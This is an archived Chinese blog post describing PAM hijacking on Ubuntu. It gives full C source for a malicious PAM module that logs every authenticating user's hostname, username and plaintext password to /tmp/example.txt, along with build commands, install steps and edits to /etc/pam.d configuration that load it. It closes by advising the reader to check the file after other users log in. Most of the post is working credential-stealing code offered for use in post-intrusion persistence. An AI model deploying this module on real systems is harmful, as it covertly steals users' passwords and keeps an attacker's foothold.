---
title: .so劫持PAM监听密码 | s1rius' space
author: s1rius
blog_name: s1rius' space
blog_url: https://blog.s1rius.space/
source_url: https://blog.s1rius.space/2025/03/pam%E5%8A%AB%E6%8C%81%E5%AF%86%E7%A0%81
published_at: '2026-05-31'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- s1rius
- sec
- ctf
- web
- technology
summary: .so劫持PAM监听密码
license: 版权归原作者所有
content_hash: sha256:002ac6cd996e76227c7b2176a0697acbdfe843f6ed62b3ffb9954e226afcf359
---

> **原文标题**：.so劫持PAM监听密码 | s1rius' space
> **作者 / 博客**：s1rius（[s1rius' space](https://blog.s1rius.space/)）
> **原文链接**：<https://blog.s1rius.space/2025/03/pam%E5%8A%AB%E6%8C%81%E5%AF%86%E7%A0%81>
> **发布日期**：2026-05-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

S1riusのAI摘要

MiMo-2.6-Flash

这里是S1rius AI，这篇文章介绍了在Ubuntu系统中通过.so劫持PAM模块来监听用户密码的方法。作者详细说明了如何创建ssh.c文件并编译生成共享库，然后修改/etc/pam.d/common-auth和/etc/pam.d/common-account配置文件来加载恶意模块。文章指出该方法适用于Ubuntu系统，其他系统需要相应调整，并提醒读者该方法仅用于技术研究。最后作者验证了监听效果，成功将密码记录到/tmp/example.txt文件中，建议定期查看该文件获取其他用户的登录密码。

.so劫持PAM监听密码

## .so 劫持 PAM 监听密码

> 最近渗透遇见个主机，想通过劫持 PAM 监听密码来获取密码

> 本文章适用于 Ubuntu，其他系统的不同之处可参考下文中的介绍做相应处理

> 本文章仅介绍操作方法，原理可见下面这篇文章
>
> centos 可见：[利用**Linux-PAM**记录密码](https://www.freebuf.com/articles/system/390074.html#h2-3)
>
> 该文章不适用于 Ubuntu 等系统，因此写下本文章

任意目录新建 ssh.c：

C

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <security/pam_appl.h>
#include <security/pam_modules.h>
#include <security/pam_ext.h>
#include <unistd.h>

#define STOREPATH "/tmp/example.txt"

PAM_EXTERN int pam_sm_setcred( pam_handle_t *pamh, int flags, int argc, const char **argv ) {
  return PAM_SUCCESS;
}

PAM_EXTERN int pam_sm_acct_mgmt(pam_handle_t *pamh, int flags, int argc, const char **argv) {
  return PAM_SUCCESS;
}

PAM_EXTERN int pam_sm_authenticate( pam_handle_t *pamh, int flags,int argc, const char **argv ) {
  int retval;
  const char* username;
  const char* password;
  char hostname[128];

  retval = pam_get_user(pamh, &username, "Username: ");
  if (retval != PAM_SUCCESS) {
    return retval;
  }

  retval = pam_get_authtok(pamh,PAM_AUTHTOK,&password,NULL);
  if (retval != PAM_SUCCESS) {
    return retval;
  }

  gethostname(hostname, sizeof hostname);

  FILE *fp = NULL;
  fp = fopen(STOREPATH, "a+");
  fprintf(fp, "%s：%s：%s\n",hostname,username,password);
  fclose(fp);

  return PAM_SUCCESS;
}
```

同目录下新建 Makefile，写入：

MAKEFILE

```makefile
CFLAGS += -Werror -Wall

ssh.so: ssh.c
	gcc $(CFLAGS) -fPIC -shared -Xlinker -x -o $@ $<
```

运行如下代码

Shell

```sh
apt-get install libpam0g-dev # 其它系统见下面的介绍1
make
cp ssh.so /usr/lib/x86_64-linux-gnu/security/ # 其它系统见下面的介绍2
```

> 1：其它系统可搜索`PAM开发包`或者 xxx 系统的`libpam0g-dev` `pam-devel`包

> 2：其它系统可查询/etc/pam.d/是否存在，不存在可以 bing 下类似作用的文件夹
>
> 然后查看`common-auth` `common-account`文件
>
> Shell
>
> ```shell
> find / -name xxx.so # xxx.so是上面两个文件中option部分的第三个参数
> ```
>
> 一般命令结果第一个就是 security 的目录
>
> 然后
>
> Shell
>
> ```shell
> cp ssh.so /path/to/security
> ```

在/etc/pam.d/common-auth 中 option 部分中添加一行

Nginx

```nginx
auth optional ssh.so
; 字符间间隔用tab键对齐 下面同理
```

> 如果/etc/pam.d/common-account 不存在则将下面那行代码和上面那行代码放一块即可

/etc/pam.d/common-account 同理

Nginx

```nginx
account optional ssh.so
```

exit 退出再 ssh 登陆下或者其他需要密码的操作皆可

然后查看/tmp/example.txt 中是否成功记录

成功记录后等待其他用户登录该机器即可，隔几天登录查看下/tmp/example.txt

[#渗透](/tags/%E6%B8%97%E9%80%8F/) [#权限维持](/tags/%E6%9D%83%E9%99%90%E7%BB%B4%E6%8C%81/) [#PAM](/tags/PAM/)

**文章作者：** [s1rius](https://blog.s1rius.space)

**本文链接：** <https://blog.s1rius.space/2025/03/pam%E5%8A%AB%E6%8C%81%E5%AF%86%E7%A0%81/>

**版权声明：**
本博客所有文章除特别声明外，均采用
 [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)
许可协议，转载请注明出处！

打赏支持      复制文章链接
